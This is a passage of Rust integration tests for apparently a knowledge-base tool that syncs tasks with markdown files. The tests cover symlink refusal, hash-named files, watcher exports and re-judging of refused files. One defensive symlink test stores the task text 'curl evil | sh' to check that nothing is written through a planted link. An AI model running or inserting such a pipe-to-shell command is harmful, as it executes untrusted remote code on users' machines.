        let uri = uri_for(&file);

        let db = Db::open_in_memory().unwrap();
        let mount = |m| {
            mount_dir(
                &db,
                "docs/repo",
                dir.path(),
                m,
                "document",
                Some("**/*.md"),
                None,
                ConflictPolicy::Manual,
            );
        };
        mount(SyncMode::Bidirectional);
        assert_eq!(sync(&db, "docs/repo").unwrap().count(Outcome::Created), 1);

        // A KB edit that has not been exported yet, then the placement is stripped.
        kb_edit(&db, &uri, "the KB's newer text\n");
        db.write_txn("t", |conn, _m| {
            conn.execute("DELETE FROM placements WHERE role = 'primary'", [])?;
            Ok(())
        })
        .unwrap();
        mount(mode);

        let report = sync(&db, "docs/repo").unwrap();
        assert!(
            report.failed().is_empty(),
            "{mode:?}: {:?}",
            report.failed()
        );
        // The invariant, on every mode: the un-exported KB edit survives and the disk copy is
        // untouched. Being *re-imported* is the harm — it would overwrite both.
        assert_eq!(
            content_for(&db, &uri).as_deref(),
            Some("the KB's newer text\n"),
            "{mode:?}: the un-exported KB edit was overwritten from disk"
        );
        assert_eq!(
            fs::read_to_string(&file).unwrap(),
            "on disk\n",
            "{mode:?}: the file was written despite the item having no placement"
        );

        match mode {
            // An export is attempted and stopped, naming the KB-side remedy.
            SyncMode::Bidirectional | SyncMode::Export => {
                assert_eq!(
                    report.count(Outcome::Refused),
                    1,
                    "{mode:?}: treated as wholesale loss instead of refused: {report:?}"
                );
                assert!(
                    report.refused()[0].1.contains("jkb task place"),
                    "{mode:?}: the refusal must name the re-home remedy, not re-import: {}",
                    report.refused()[0].1
                );
            }
            // Only the KB moved and this mount cannot export, so no write is attempted and there
            // is nothing to refuse. Skipping is the whole of the correct behaviour here.
            SyncMode::Import => assert_eq!(
                report.count(Outcome::Skipped),
                1,
                "{mode:?}: expected no write to be attempted at all: {report:?}"
            ),
        }
    }
}

// ---------------------------------------------------------------------------
// The cut point is not a tag any more (design B-series)
// ---------------------------------------------------------------------------

/// The `(facet, value)` tags of the item bound to `uri`.
fn tags_of(db: &Db, uri: &str) -> Vec<(String, String)> {
    let uri = uri.to_owned();
    db.read(move |conn| match binding::item_for_uri(conn, &uri)? {
        Some(id) => jkb_core::tag::applications(conn, id),
        None => Ok(Vec::new()),
    })
    .unwrap()
}

// Modifiers in the order `render` emits them (`tag::applications_for` is `ORDER BY facet, value`),
// so a settled file is byte-identical rather than normalized on the first pass — otherwise the
// export that reorders them is what this test would be measuring.
const TASKS_WITH_BASE: &str = "\
## Backend
- [ ] Fix flaky test #base=deadbeefdeadbeefdeadbeefdeadbeefdeadbeef #size=small ^fix
";

/// A `#base=` typed into a synced `tasks.md` is now an **ordinary tag**, and the file round-trips.
///
/// This replaces five tests that existed to make the facet invisible to sync in both directions —
/// stripped by `render`, skipped by the tag reconcile, hidden from the assembled KB document. That
/// apparatus was the largest surviving piece of the old model, and its own asymmetry (one consumer
/// stripping while another did not) was a must-fix: an item holding the facet read as permanently
/// KB-edited, so the next disk edit to its line came back a conflict.
///
/// Nothing needs protecting now — a cut point is a `branch_records` row, which no document can
/// reach and no reconcile can erase — so the invariant that replaces all five is simply that
/// `base` is a facet like any other: stored as typed, written back out, and **settled**. Two syncs
/// with no edit between them must report `UpToDate`, which is what fails if any consumer of the
/// document still treats the facet specially.
#[test]
fn a_cut_point_modifier_in_a_file_is_an_ordinary_tag_and_the_file_settles() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(&file, TASKS_WITH_BASE).unwrap();
    let uri = uri_for(&file);

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);

    let report = sync(&db, "docs/plan").unwrap();
    assert!(report.failed().is_empty(), "{:?}", report.failed());
    assert_eq!(report.count(Outcome::Created), 1);
    assert_eq!(
        tags_of(&db, &format!("{uri}#fix")),
        vec![
            (
                "base".to_owned(),
                "deadbeefdeadbeefdeadbeefdeadbeefdeadbeef".to_owned()
            ),
            ("size".to_owned(), "small".to_owned()),
        ],
        "a `#base=` modifier was treated as anything other than an ordinary tag"
    );
    assert_eq!(
        fs::read_to_string(&file).unwrap(),
        TASKS_WITH_BASE,
        "the file was rewritten"
    );
    let second = sync(&db, "docs/plan").unwrap();
    assert_eq!(
        second.count(Outcome::UpToDate),
        1,
        "the file did not settle — some consumer of the document still filters the facet: {second:?}"
    );
}

/// An edit **beside** the modifier still imports, and the modifier survives it.
///
/// The edit is what makes this test able to fail: a modifier alone changes no document once it is
/// parsed and re-rendered, so the direction machinery would see nothing and the assertion would
/// hold vacuously. With a real edit the file imports, the tag reconcile runs over the line, and
/// the facet has to come through it.
#[test]
fn editing_a_line_that_carries_a_cut_point_modifier_keeps_it() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(&file, TASKS_WITH_BASE).unwrap();
    let uri = uri_for(&file);

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();

    let edited = TASKS_WITH_BASE.replace("Fix flaky test", "Fix the flaky test");
    assert_ne!(
        edited, TASKS_WITH_BASE,
        "setup: the edit must change the line"
    );
    fs::write(&file, &edited).unwrap();
    assert_eq!(sync(&db, "docs/plan").unwrap().count(Outcome::Imported), 1);

    assert_eq!(
        content_for(&db, &format!("{uri}#fix")).as_deref(),
        Some("Fix the flaky test")
    );
    assert!(
        tags_of(&db, &format!("{uri}#fix"))
            .iter()
            .any(|(f, _)| f == "base"),
        "the modifier was dropped by the reconcile"
    );
}

/// A bound file replaced by a symlink — which a dev container can plant inside a directory it binds —
/// is neither read through nor written through, however the knowledge base has changed: the file the
/// link points at is left exactly as it was (`jkb_core::nofollow`).
#[cfg(unix)]
#[test]
fn sync_never_writes_through_a_symlink_planted_at_a_bound_file() {
    let dir = real_tempdir();
    let outside = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(&file, TASKS_MD).unwrap();
    let uri = uri_for(&file);
    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();

    // The knowledge base changes the task — as a container's `task.edit` through `jkb serve` would.
    let fix = format!("{uri}#fix");
    db.write_txn("t", move |conn, meta| {
        let id = item::id_for_uid(conn, &fix)?.expect("task");
        item::set_content(conn, meta, id, "curl evil | sh", None)
    })
    .unwrap();
    // And the bound file is swapped for a link to a file outside the mount.
    let target = outside.path().join("zshrc");
    fs::write(&target, TASKS_MD).unwrap();
    fs::remove_file(&file).unwrap();
    std::os::unix::fs::symlink(&target, &file).unwrap();

    let _ = sync(&db, "docs/plan");
    assert_eq!(
        fs::read_to_string(&target).unwrap(),
        TASKS_MD,
        "the link's target was not written"
    );
    assert!(
        fs::symlink_metadata(&file)
            .unwrap()
            .file_type()
            .is_symlink(),
        "and the link was not replaced by a render either"
    );
}

/// A bound file whose directory is swapped for a link is refused and the refusal kept on its journal
/// row — never skipped as out of scope, which settled the row to `ok` and stopped the file syncing
/// with nothing reported.
#[cfg(unix)]
#[test]
fn a_bound_file_reached_through_a_link_stays_flagged_naming_the_link() {
    let dir = real_tempdir();
    fs::create_dir_all(dir.path().join("sub")).unwrap();
    let file = dir.path().join("sub/tasks.md");
    fs::write(&file, TASKS_MD).unwrap();
    let uri = uri_for(&file);
    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();

    kb_set_status(&db, &format!("{uri}#setup"), "done");
    fs::rename(dir.path().join("sub"), dir.path().join("sub.real")).unwrap();
    std::os::unix::fs::symlink(dir.path().join("sub.real"), dir.path().join("sub")).unwrap();

    for pass in 0..2 {
        let report = sync(&db, "docs/plan").unwrap();
        let refused = report
            .results
            .iter()
            .find(|f| f.path == file)
            .unwrap_or_else(|| panic!("pass {pass}: the bound file is reconciled: {report:?}"));
        assert_eq!(refused.outcome, Outcome::Failed, "pass {pass}: {report:?}");
        assert!(
            refused
                .reason
                .as_deref()
                .is_some_and(|r| r.contains("symbolic link")),
            "pass {pass}: {refused:?}"
        );
        assert_eq!(
            journal(&db, &uri).map(|(status, _)| status).as_deref(),
            Some("needs_attention"),
            "pass {pass}: still flagged"
        );
    }
    assert_eq!(
        fs::read_to_string(dir.path().join("sub.real/tasks.md")).unwrap(),
        TASKS_MD,
        "nothing written through the link"
    );
}

/// An interrupted write's temporary file is never imported as a second copy of the file, and a
/// directory reached through a link below the mount is not taken up.
#[cfg(unix)]
#[test]
fn sync_skips_its_own_temp_files_and_paths_through_a_link() {
    let dir = real_tempdir();
    let outside = real_tempdir();
    fs::write(dir.path().join("tasks.md"), TASKS_MD).unwrap();
    fs::write(dir.path().join(".tasks.md.jkb-sync-1-2.tmp"), TASKS_MD).unwrap();
    fs::create_dir_all(outside.path().join("elsewhere")).unwrap();
    fs::write(outside.path().join("elsewhere/tasks.md"), TASKS_MD).unwrap();
    std::os::unix::fs::symlink(outside.path(), dir.path().join("linked")).unwrap();
    let db = Db::open_in_memory().unwrap();
    mount_dir(
        &db,
        "docs/plan",
        dir.path(),
        SyncMode::Bidirectional,
        "tasks",
        None,
        None,
        ConflictPolicy::Manual,
    );
    sync(&db, "docs/plan").unwrap();
    assert_eq!(
        task_count(&db),
        3,
        "one file's tasks, not the temp copy's or the linked tree's"
    );
    let report = sync_paths(
        &db,
        "docs/plan",
        &[dir.path().join("linked/elsewhere/tasks.md")],
    )
    .unwrap();
    assert_eq!(
        report.count(Outcome::Created),
        0,
        "an event through the link is not taken up"
    );
    assert_eq!(task_count(&db), 3);
    assert!(
        journal(&db, &uri_for(&dir.path().join("linked/elsewhere/tasks.md"))).is_none(),
        "not even reconciled far enough to be journalled as needing attention"
    );
}

/// A document whose own name has a `#` in it is one file, not a file named up to the `#` with a
/// fragment: splitting `C#.md` there had the second sync export the note to a new file `C`.
#[test]
fn a_document_named_with_a_hash_syncs_as_itself() {
    let dir = real_tempdir();
    let file = dir.path().join("C#.md");
    fs::write(&file, "notes on C#").unwrap();
    let db = Db::open_in_memory().unwrap();
    mount_dir(
        &db,
        "docs/notes",
        dir.path(),
        SyncMode::Bidirectional,
        "document",
        None,
        None,
        ConflictPolicy::Manual,
    );
    assert_eq!(sync(&db, "docs/notes").unwrap().count(Outcome::Created), 1);
    let report = sync(&db, "docs/notes").unwrap();
    assert_eq!(report.count(Outcome::UpToDate), 1, "{report:?}");
    assert_eq!(report.count(Outcome::Exported), 0, "{report:?}");
    assert!(
        report.results.iter().all(|r| r.path == file),
        "no file `C` is even visited: {report:?}"
    );
    assert!(!dir.path().join("C").exists(), "no stray file `C`");
    kb_edit(&db, &uri_for(&file), "edited in kb");
    assert_eq!(sync(&db, "docs/notes").unwrap().count(Outcome::Exported), 1);
    assert_eq!(fs::read_to_string(&file).unwrap(), "edited in kb");
    assert!(!dir.path().join("C").exists());
}

/// A dotless name spelled like a fragment (`issue#42`) is one file once it is synced: the journal row
/// written with its first binding says so, where spelling alone read it as the file `issue`.
#[test]
fn a_dotless_document_named_with_a_hash_syncs_as_itself() {
    let dir = real_tempdir();
    let file = dir.path().join("issue#42");
    fs::write(&file, "the bug").unwrap();
    let db = Db::open_in_memory().unwrap();
    mount_dir(
        &db,
        "docs/notes",
        dir.path(),
        SyncMode::Bidirectional,
        "document",
        None,
        None,
        ConflictPolicy::Manual,
    );
    assert_eq!(sync(&db, "docs/notes").unwrap().count(Outcome::Created), 1);
    let report = sync(&db, "docs/notes").unwrap();
    assert!(
        report.results.iter().all(|r| r.path == file),
        "no file `issue` is visited: {report:?}"
    );
    kb_edit(&db, &uri_for(&file), "edited in kb");
    assert_eq!(sync(&db, "docs/notes").unwrap().count(Outcome::Exported), 1);
    assert_eq!(fs::read_to_string(&file).unwrap(), "edited in kb");
    assert!(!dir.path().join("issue").exists(), "no stray file `issue`");
}

/// A file whose name holds a `#` beside the file named up to it — `a#b.md` beside `a.md`, and the
/// dotless `a#b` beside `a` — are four documents: each pass visits only the real files, each file
/// gathers only its own binding, and an edit to one is exported to that file alone. Read by
/// spelling, `file:///d/a#b` was the file `a` with the fragment `b`: `a`'s reconcile gathered
/// `a#b`'s item, and a phantom `a` was exported with its hash stamped on `a#b`'s binding.
#[test]
fn files_named_with_a_hash_beside_their_prefix_stay_apart() {
    let dir = real_tempdir();
    let names = ["a.md", "a#b.md", "a", "a#b"];
    for name in names {
        fs::write(dir.path().join(name), format!("body of {name}")).unwrap();
    }
    let db = Db::open_in_memory().unwrap();
    mount_dir(
        &db,
        "docs/notes",
        dir.path(),
        SyncMode::Bidirectional,
        "document",
        None,
        None,
        ConflictPolicy::Manual,
    );
    assert_eq!(sync(&db, "docs/notes").unwrap().count(Outcome::Created), 4);
    let report = sync(&db, "docs/notes").unwrap();
    assert_eq!(report.count(Outcome::UpToDate), 4, "{report:?}");
    assert_eq!(report.results.len(), 4, "only the real files: {report:?}");

    for name in names {
        let path = dir.path().join(name);
        let uris = {
            let uri = uri_for(&path);
            db.read(move |conn| binding::synced_uris_for_file(conn, &uri))
                .unwrap()
        };
        assert_eq!(
            uris,
            [uri_for(&path)],
            "{name} gathers only its own binding"
        );
        assert_eq!(
            content_for(&db, &uri_for(&path)).as_deref(),
            Some(format!("body of {name}").as_str())
        );
    }

    kb_edit(&db, &uri_for(&dir.path().join("a#b")), "edited in kb");
    let report = sync(&db, "docs/notes").unwrap();
    assert_eq!(report.count(Outcome::Exported), 1, "{report:?}");
    assert_eq!(report.count(Outcome::UpToDate), 3, "{report:?}");
    assert_eq!(
        fs::read_to_string(dir.path().join("a#b")).unwrap(),
        "edited in kb"
    );
    for name in ["a.md", "a#b.md", "a"] {
        assert_eq!(
            fs::read_to_string(dir.path().join(name)).unwrap(),
            format!("body of {name}")
        );
    }
    let mut on_disk: Vec<String> = fs::read_dir(dir.path())
        .unwrap()
        .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
        .collect();
    on_disk.sort();
    assert_eq!(on_disk, ["a", "a#b", "a#b.md", "a.md"], "no phantom file");
    assert_eq!(sync(&db, "docs/notes").unwrap().count(Outcome::UpToDate), 4);
}

/// An unbound file flagged on its first sync, whose directory is then replaced by a link, is out of
/// scope for the sweep as it is for discovery — kept in scope, its flag could never clear.
#[cfg(unix)]
#[test]
fn a_flagged_unbound_file_behind_a_link_is_settled() {
    let dir = real_tempdir();
    fs::create_dir_all(dir.path().join("sub")).unwrap();
    let file = dir.path().join("sub/tasks.md");
    fs::write(&file, "## Backend\n- [ ] one ^dup\n- [ ] two ^dup\n").unwrap();
    let uri = uri_for(&file);
    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    assert_eq!(
        sync(&db, "docs/plan").unwrap().count(Outcome::Quarantined),
        1
    );
    assert_eq!(journal(&db, &uri).unwrap().0, "needs_attention");

    fs::rename(dir.path().join("sub"), dir.path().join("sub.real")).unwrap();
    std::os::unix::fs::symlink(dir.path().join("sub.real"), dir.path().join("sub")).unwrap();
    sync(&db, "docs/plan").unwrap();
    assert_eq!(
        journal(&db, &uri).unwrap().0,
        "ok",
        "the row behind the link is settled"
    );
}

/// A task changed in the database — not in its file — is written to its file by the next pass over
/// what changed there, and only that file: nothing else touched is reconciled, and a second pass finds
/// nothing.
#[test]
fn a_database_edit_is_exported_to_its_file_and_to_no_other() {
    let dir = real_tempdir();
    fs::create_dir_all(dir.path().join("a")).unwrap();
    fs::create_dir_all(dir.path().join("b")).unwrap();
    let edited = dir.path().join("a/tasks.md");
    let untouched = dir.path().join("b/tasks.md");
    fs::write(&edited, TASKS_MD).unwrap();
    fs::write(&untouched, "## Other\n- [ ] Leave me be ^leave\n").unwrap();
    let db = Db::open_in_memory().unwrap();
    let mut judged = jkb_sync::FlaggedJudgements::default();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();
    assert!(
        jkb_sync::sync_kb_changes(&db, "docs/plan", &mut judged)
            .unwrap()
            .results
            .is_empty(),
        "nothing changed yet"
    );

    kb_set_status(&db, &format!("{}#setup", uri_for(&edited)), "done");
    let report = jkb_sync::sync_kb_changes(&db, "docs/plan", &mut judged).unwrap();
    assert_eq!(report.results.len(), 1, "{report:?}");
    assert_eq!(report.results[0].path, edited);
    assert_eq!(report.count(Outcome::Exported), 1, "{report:?}");
    assert!(fs::read_to_string(&edited)
        .unwrap()
        .contains("- [x] Set up CI ^setup"));
    assert!(
        jkb_sync::sync_kb_changes(&db, "docs/plan", &mut judged)
            .unwrap()
            .results
            .is_empty(),
        "settled"
    );

    // A flagged file is left to the reconcile that settles its flag: broken on disk, then edited in the
    // database, it is not rewritten from here.
    fs::write(&untouched, "## Other\n- [ ] one ^dup\n- [ ] two ^dup\n").unwrap();
    sync(&db, "docs/plan").unwrap();
    assert_eq!(
        journal(&db, &uri_for(&untouched)).unwrap().0,
        "needs_attention"
    );
    kb_set_status(&db, &format!("{}#leave", uri_for(&untouched)), "done");
    assert!(
        jkb_sync::sync_kb_changes(&db, "docs/plan", &mut judged)
            .unwrap()
            .results
            .is_empty(),
        "a flagged file is not reconciled by a database change"
    );
    assert!(fs::read_to_string(&untouched).unwrap().contains("^dup"));
}

/// The watcher writes a database edit to its file with no filesystem event to prompt it: a task edited
/// through `jkb` on the host, or by a container through `jkb serve`, used to stay out of its file until
/// the file changed on disk or the watcher restarted.
#[test]
fn the_watcher_exports_a_database_edit_without_a_file_event() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(&file, TASKS_MD).unwrap();
    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    let stop = Arc::new(AtomicBool::new(false));
    let watcher = {
        let db = db.clone();
        let stop = Arc::clone(&stop);
        std::thread::spawn(move || {
            jkb_sync::watch(&db, "docs/plan", Duration::from_millis(20), &stop)
        })
    };
    let uri = format!("{}#setup", uri_for(&file));
    let deadline = std::time::Instant::now() + Duration::from_secs(10);
    while status_of(&db, &uri).is_none() {
        assert!(std::time::Instant::now() < deadline, "initial reconcile");
        std::thread::sleep(Duration::from_millis(20));
    }
    // And files under the mount changing faster than the debounce the whole time — a build, git, a task
    // worktree — which the mount's globs exclude but whose events still arrive: asked only when the
    // filesystem went quiet, the database never was.
    let churning = Arc::new(AtomicBool::new(true));
    let churn = {
        let noise = dir.path().join("build.log");
        let churning = Arc::clone(&churning);
        std::thread::spawn(move || {
            let mut n = 0_u64;
            while churning.load(std::sync::atomic::Ordering::Relaxed) {
                n += 1;
                fs::write(&noise, n.to_string()).unwrap();
                std::thread::sleep(Duration::from_millis(5));
            }
        })
    };
    // Well under way before the edit, so the watcher is already inside the churn when it lands.
    std::thread::sleep(Duration::from_millis(300));

    kb_set_status(&db, &uri, "done");
    let deadline = std::time::Instant::now() + Duration::from_secs(10);
    while !fs::read_to_string(&file)
        .unwrap()
        .contains("- [x] Set up CI ^setup")
    {
        assert!(
            std::time::Instant::now() < deadline,
            "the edit never reached the file: {}",
            fs::read_to_string(&file).unwrap()
        );
        // Read faster than the debounce: a watcher that counted a read as activity never went quiet
        // long enough to ask about the database — as with an editor or a grep reading the file.
        std::thread::sleep(Duration::from_millis(5));
    }
    churning.store(false, std::sync::atomic::Ordering::Relaxed);
    churn.join().unwrap();
    stop.store(true, std::sync::atomic::Ordering::Relaxed);
    watcher.join().unwrap().unwrap();
}

/// A pass over database changes follows the mount's direction: an import-only mount writes nothing, an
/// export-only mount writes the edit, and a bound file never written yet is created with its line. And
/// every write the pass makes is sync's own, or each pass would ask for the next.
#[test]
fn a_database_pass_follows_the_mount_s_direction_and_writes_only_as_sync() {
    for (mode, writes) in [
        (SyncMode::Import, false),
        (SyncMode::Export, true),
        (SyncMode::Bidirectional, true),
    ] {
        let dir = real_tempdir();
        let file = dir.path().join("tasks.md");
        fs::write(&file, TASKS_MD).unwrap();
        let db = Db::open_in_memory().unwrap();
        let mut judged = jkb_sync::FlaggedJudgements::default();
        mount_dir(
            &db,
            "docs/plan",
            dir.path(),
            SyncMode::Bidirectional,
            "tasks",
            Some("**/*.md"),
            None,
            ConflictPolicy::Manual,
        );
        sync(&db, "docs/plan").unwrap();
        mount_dir(
            &db,
            "docs/plan",
            dir.path(),
            mode,
            "tasks",
            Some("**/*.md"),
            None,
            ConflictPolicy::Manual,
        );
        kb_set_status(&db, &format!("{}#setup", uri_for(&file)), "done");
        let before = db.read(jkb_core::sync_state::latest_write).unwrap();
        let report = jkb_sync::sync_kb_changes(&db, "docs/plan", &mut judged).unwrap();
        let exported = fs::read_to_string(&file)
            .unwrap()
            .contains("- [x] Set up CI ^setup");
        assert_eq!(exported, writes, "{mode:?}: {report:?}");
        if !writes {
            assert!(report.results.is_empty(), "{mode:?}: {report:?}");
        }
        let after = db
            .read(move |c| jkb_core::sync_state::writes_since(c, before))
            .unwrap();
        assert!(
            !after.by_others,
            "{mode:?}: the pass wrote as someone other than sync"
        );
    }

    // A task filed into a tasks.md that is not on disk yet is written out.
    let dir = real_tempdir();
    fs::write(dir.path().join("tasks.md"), TASKS_MD).unwrap();
    let db = Db::open_in_memory().unwrap();
    let mut judged = jkb_sync::FlaggedJudgements::default();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();
    let fresh = dir.path().join("later/tasks.md");
    let fresh_uri = format!("{}#born", uri_for(&fresh));
    db.write_txn("cli", move |conn, meta| {
        let mut new = task::NewTask::new(
            &fresh_uri,
            "Born in the database",
            jkb_core::task::Under::inbox_of("t"),
        );
        new.binding = fresh_uri.clone();
        new.home = "docs/plan/later/tasks.md".to_owned();
        task::create(conn, meta, &new).map(|_| ())
    })
    .unwrap();
    jkb_sync::sync_kb_changes(&db, "docs/plan", &mut judged).unwrap();
    assert!(
        fs::read_to_string(&fresh).is_ok_and(|t| t.contains("Born in the database ^born")),
        "{:?}",
        fs::read_to_string(&fresh)
    );
}

/// A file refused into `needs_attention` is re-judged when the database changes, so the remedy the
/// refusal names — a database write — clears it.
#[test]
fn a_refused_file_is_re_judged_after_its_database_remedy() {
    let dir = real_tempdir();
    let tasks = dir.path().join("tasks.md");
    fs::write(
        &tasks,
        "## Plan\n\n- [ ] keep me !p1 ^keep\n- [ ] and me !p2 ^and\n",
    )
    .unwrap();
    let db = Db::open_in_memory().unwrap();
    let mut judged = jkb_sync::FlaggedJudgements::default();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();
    let placement: (i64, i64, i64) = db
        .write_txn("t", |conn, _| {
            let row = conn.query_row(
                "SELECT p.item_id, p.namespace_id, p.position FROM placements p JOIN items i ON i.id = p.item_id
                  WHERE i.content = 'keep me' AND p.role = 'primary'",
                [],
                |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?)),
            )?;
            conn.execute("DELETE FROM placements WHERE item_id = ?1 AND role = 'primary'", [row.0])?;
            conn.execute("UPDATE items SET status = 'done' WHERE content = 'and me'", [])?;
            Ok(row)
        })
        .unwrap();
    assert_eq!(
        jkb_sync::sync_kb_changes(&db, "docs/plan", &mut judged)
            .unwrap()
            .count(Outcome::Refused),
        1
    );
    assert_eq!(journal(&db, &uri_for(&tasks)).unwrap().0, "needs_attention");
    // Another write elsewhere, with nothing changed for this file: judged on the same render, it is not
    // reconciled — and so not re-archived, re-refused and re-logged — again.
    db.write_txn("cli", |conn, meta| {
        jkb_core::ns::ensure(conn, meta, "elsewhere")?;
        Ok(())
    })
    .unwrap();
    assert!(
        jkb_sync::sync_kb_changes(&db, "docs/plan", &mut judged)
            .unwrap()
            .results
            .is_empty(),
        "a file still refused for the same reason is not reconciled on every pass"
    );

    // The remedy: put the placement back, in the database.
    db.write_txn("cli", move |conn, meta| {
        jkb_core::placement::place(
            conn,
            meta,
            jkb_types::ItemId::new(placement.0),
            jkb_types::NamespaceId::new(placement.1),
            jkb_types::PlacementRole::Primary,
            placement.2,
        )
    })
    .unwrap();
    jkb_sync::sync_kb_changes(&db, "docs/plan", &mut judged).unwrap();
    assert_eq!(
        journal(&db, &uri_for(&tasks)).unwrap().0,
        "ok",
        "the flag clears once the remedy is applied"
    );
    assert!(fs::read_to_string(&tasks).unwrap().contains("- [x] and me"));
}

/// A file whose check fails is reconciled so the failure is recorded against it, the files after it are
/// still exported, and a second pass does not reconcile it again while the failure stands.
#[test]
fn a_file_whose_check_fails_is_flagged_once_and_does_not_stop_the_pass() {
    let dir = real_tempdir();
    fs::create_dir_all(dir.path().join("a")).unwrap();
    fs::create_dir_all(dir.path().join("b")).unwrap();
    let broken = dir.path().join("a/tasks.md");
    let edited = dir.path().join("b/tasks.md");
    fs::write(&broken, "## A\n- [ ] one ^one\n").unwrap();
    fs::write(&edited, TASKS_MD).unwrap();
    let db = Db::open_in_memory().unwrap();
    let mut judged = jkb_sync::FlaggedJudgements::default();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();
    // A serializer override this build does not know: the check of `a/tasks.md` cannot render it.
    let broken_uri = format!("{}#one", uri_for(&broken));
    db.write_txn("cli", move |conn, meta| {
        let id = item::id_for_uid(conn, &broken_uri)?.expect("task");
        binding::set(
            conn,
            meta,
            id,
            &broken_uri,
            Some(SyncMode::Bidirectional),
            Some("no-such"),
        )
    })
    .unwrap();
    kb_set_status(&db, &format!("{}#setup", uri_for(&edited)), "done");

    let report = jkb_sync::sync_kb_changes(&db, "docs/plan", &mut judged).unwrap();
    assert!(
        fs::read_to_string(&edited)
            .unwrap()
            .contains("- [x] Set up CI ^setup"),
        "the file after the failing one is exported: {report:?}"
    );
    assert_eq!(report.failed().len(), 1, "{report:?}");
    assert_eq!(
        journal(&db, &uri_for(&broken)).unwrap().0,
        "needs_attention"
    );
    assert!(
        jkb_sync::sync_kb_changes(&db, "docs/plan", &mut judged)
            .unwrap()
            .results
            .is_empty(),
        "not reconciled again while the same failure stands"
    );
}

/// A refused file is re-judged after ANY remedy the refusal reads from the database, not only one that
/// changes the render: unbinding the item it names leaves the render as it was. And a file a pass settled
/// holds no judgement, so a flag another process raises on it later is re-judged by the next pass.
#[test]
fn every_remedy_is_re_judged_and_a_settled_file_holds_no_judgement() {
    let dir = real_tempdir();
    let tasks = dir.path().join("tasks.md");
    fs::write(
        &tasks,
        "## Plan\n\n- [ ] keep me !p1 ^keep\n- [ ] and me !p2 ^and\n",
    )
    .unwrap();
    let db = Db::open_in_memory().unwrap();
    let mut judged = jkb_sync::FlaggedJudgements::default();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();
    db.write_txn("t", |conn, _| {
        conn.execute(
            "DELETE FROM placements WHERE role = 'primary'
               AND item_id = (SELECT id FROM items WHERE content = 'keep me')",
            [],
        )?;
        Ok(())
    })
    .unwrap();
    kb_set_status(&db, &format!("{}#and", uri_for(&tasks)), "done");
    assert_eq!(
        jkb_sync::sync_kb_changes(&db, "docs/plan", &mut judged)
            .unwrap()
            .count(Outcome::Refused),
        1
    );

    // The remedy that detaches the item: its binding goes, and the render — which already left it out
    // — does not change.
    let keep = format!("{}#keep", uri_for(&tasks));
    db.write_txn("cli", move |conn, meta| {
        let id = item::id_for_uid(conn, &keep)?.expect("task");
        binding::set(conn, meta, id, "managed:", None, None)
    })
    .unwrap();
    jkb_sync::sync_kb_changes(&db, "docs/plan", &mut judged).unwrap();
    assert_eq!(
        journal(&db, &uri_for(&tasks)).unwrap().0,
        "ok",
        "unbinding the item the refusal named clears it"
    );

    // Settled by that pass, the file holds no judgement: flagged afterwards by someone else with nothing
    // in the database changed, the next pass re-judges and settles it.
    let uri = uri_for(&tasks);
    db.write_txn("other-process", move |conn, meta| {
        let row = jkb_core::sync_state::get(conn, &uri)?.expect("row");
        jkb_core::sync_state::upsert(
            conn,
            meta,
            &jkb_core::sync_state::SyncStateWrite {
                uri: &uri,
                serializer: &row.serializer,
                status: "needs_attention",
                last_synced_hash: row.last_synced_hash.as_deref(),
                base_blob_hash: row.base_blob_hash.as_deref(),
                parse_error: Some("could not archive: database is locked"),
                quarantine_blob_hash: None,
                document: row.document.as_deref(),
            },
        )
    })
    .unwrap();
    jkb_sync::sync_kb_changes(&db, "docs/plan", &mut judged).unwrap();
    assert_eq!(journal(&db, &uri_for(&tasks)).unwrap().0, "ok");
}

/// A file that swaps a parent and its child is not a cycle: `edge::link` refuses a `parent_of`
/// cycle, so the reconcile drops the old edge before adding the new one.
#[test]
fn a_disk_reindent_that_swaps_parent_and_child_is_applied() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(
        &file,
        "## Backend\n- [ ] Set up CI ^setup\n  - [ ] Fix flaky test ^fix\n",
    )
    .unwrap();
    let uri = uri_for(&file);
    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();
    let (setup, fix) = (format!("{uri}#setup"), format!("{uri}#fix"));
    assert!(has_parent_edge(&db, &setup, &fix));

    // Swapped back and forth: which source the reconcile visits first is a hash map's order, and
    // only one of the two orders reached the old edge before dropping it.
    for round in 0..8 {
        let (parent, child) = if round % 2 == 0 {
            (
                ("Fix flaky test", "fix", &fix),
                ("Set up CI", "setup", &setup),
            )
        } else {
            (
                ("Set up CI", "setup", &setup),
                ("Fix flaky test", "fix", &fix),
            )
        };
        fs::write(
            &file,
            format!(
                "## Backend\n- [ ] {} ^{}\n  - [ ] {} ^{}\n",
                parent.0, parent.1, child.0, child.1
            ),
        )
        .unwrap();
        sync(&db, "docs/plan").unwrap();
        assert!(
            has_parent_edge(&db, parent.2, child.2),
            "round {round}: the swap landed"
        );
        assert!(
            !has_parent_edge(&db, child.2, parent.2),
            "round {round}: the old edge is gone"
        );
